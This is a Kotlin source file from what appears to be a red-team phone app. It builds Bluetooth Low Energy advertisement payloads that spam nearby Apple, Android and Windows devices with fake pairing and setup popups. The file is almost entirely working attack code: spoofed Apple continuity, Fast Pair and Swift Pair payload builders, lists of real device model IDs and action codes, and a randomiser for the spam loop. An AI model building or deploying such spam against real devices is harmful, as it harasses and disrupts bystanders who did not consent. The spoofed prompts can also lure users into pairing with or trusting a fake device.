package com.valkyrie.companion

import kotlin.random.Random

/**
 * Red-team phone-native BLE advert spam. Pure payload builders — no Android deps, unit-tested. The
 * screen broadcasts these via Android's BluetoothLeAdvertiser to pop pairing/setup prompts on nearby
 * devices: Apple proximity-pairing + nearby-action (iOS popups), Google Fast Pair (Android), and
 * Microsoft Swift Pair (Windows). Payload structures follow the documented continuity / Fast Pair /
 * Swift Pair formats.
 *
 * Phone advertising is weaker than the BFFB's `blespam` (Android rate-limits adverts and recent OSes
 * filter many of these), so this is the no-board convenience path; the Marauder BLE spam is stronger.
 */
object BleSpam {
    enum class Kind { APPLE_PAIR, APPLE_ACTION, FASTPAIR, SWIFTPAIR }

    data class Advert(
        val label: String,
        val manufacturerId: Int? = null,
        val manufacturerData: ByteArray? = null,
        val serviceUuid16: Int? = null,
        val serviceData: ByteArray? = null,
    )

    private const val APPLE = 0x004C
    private const val MICROSOFT = 0x0006
    private const val FASTPAIR_UUID = 0xFE2C

    /** Apple proximity-pairing popup (AirPods-style). */
    fun appleProximity(model: Int, rnd: Random): Advert {
        val d = ByteArray(25)
        d[0] = 0x07            // continuity type: proximity pairing
        d[1] = 0x19            // length (25)
        d[2] = 0x07            // prefix
        d[3] = (model ushr 8).toByte()
        d[4] = model.toByte()
        d[5] = 0x55            // status
        for (i in 6 until d.size) d[i] = rnd.nextInt(256).toByte()
        return Advert("Apple pair ${"%04X".format(model)}", manufacturerId = APPLE, manufacturerData = d)
    }

    /** Apple nearby-action prompt (AppleTV setup, "Setup New iPhone", …). */
    fun appleAction(action: Int, rnd: Random): Advert {
        val d = byteArrayOf(
            0x0F, 0x05, 0xC1.toByte(), action.toByte(),
            rnd.nextInt(256).toByte(), rnd.nextInt(256).toByte(), rnd.nextInt(256).toByte(),
        )
        return Advert("Apple action ${"%02X".format(action)}", manufacturerId = APPLE, manufacturerData = d)
    }

    /** Google Fast Pair discoverable advert (3-byte model id). */
    fun fastPair(modelId: Int): Advert {
        val d = byteArrayOf((modelId ushr 16).toByte(), (modelId ushr 8).toByte(), modelId.toByte())
        return Advert("Fast Pair ${"%06X".format(modelId)}", serviceUuid16 = FASTPAIR_UUID, serviceData = d)
    }

    /** Microsoft Swift Pair "new device" prompt. */
    fun swiftPair(name: String): Advert {
        val d = byteArrayOf(0x03, 0x00, 0x80.toByte()) + name.toByteArray(Charsets.UTF_8)
        return Advert("Swift Pair “$name”", manufacturerId = MICROSOFT, manufacturerData = d)
    }

    val appleModels: List<Pair<String, Int>> = listOf(
        "AirPods" to 0x0220, "AirPods Pro" to 0x0E20, "AirPods Max" to 0x0A20, "AirPods Gen2" to 0x0F20,
        "AirPods Gen3" to 0x1320, "AirPods Pro 2" to 0x1420, "Beats Studio Buds" to 0x1120,
        "Beats Fit Pro" to 0x1220, "Beats Flex" to 0x1020, "PowerBeats Pro" to 0x0B20,
    )

    val appleActions: List<Pair<String, Int>> = listOf(
        "AppleTV Setup" to 0x27, "AppleTV Pair" to 0x13, "Join This AppleTV" to 0x20, "AppleTV Audio" to 0x19,
        "AppleTV Colour" to 0x1E, "Setup New iPhone" to 0x09, "Transfer Number" to 0x02, "HomePod Setup" to 0x0B,
        "New AirTag" to 0x06, "Apple Vision Pro" to 0x24,
    )

    val fastPairModels: List<Pair<String, Int>> = listOf(
        "Bose QC" to 0xCD8256, "Pixel Buds" to 0x02AA91, "Sony WF" to 0x0E31C4, "JBL" to 0x0B2CA5,
        "Bose NC 700" to 0x0000F0, "Flipper" to 0x92BBBD, "LG" to 0x02D815, "Fast Pair" to 0x92FE8F,
    )

    private val swiftNames = listOf("Valkyrie", "Wireless Mouse", "Surface Pen", "Keyboard", "Headset", "Speaker")

    /** A random advert of the given kind — the spam loop cycles these. */
    fun random(kind: Kind, rnd: Random): Advert = when (kind) {
        Kind.APPLE_PAIR -> appleProximity(appleModels.random(rnd).second, rnd)
        Kind.APPLE_ACTION -> appleAction(appleActions.random(rnd).second, rnd)
        Kind.FASTPAIR -> fastPair(fastPairModels.random(rnd).second)
        Kind.SWIFTPAIR -> swiftPair(swiftNames.random(rnd))
    }
}
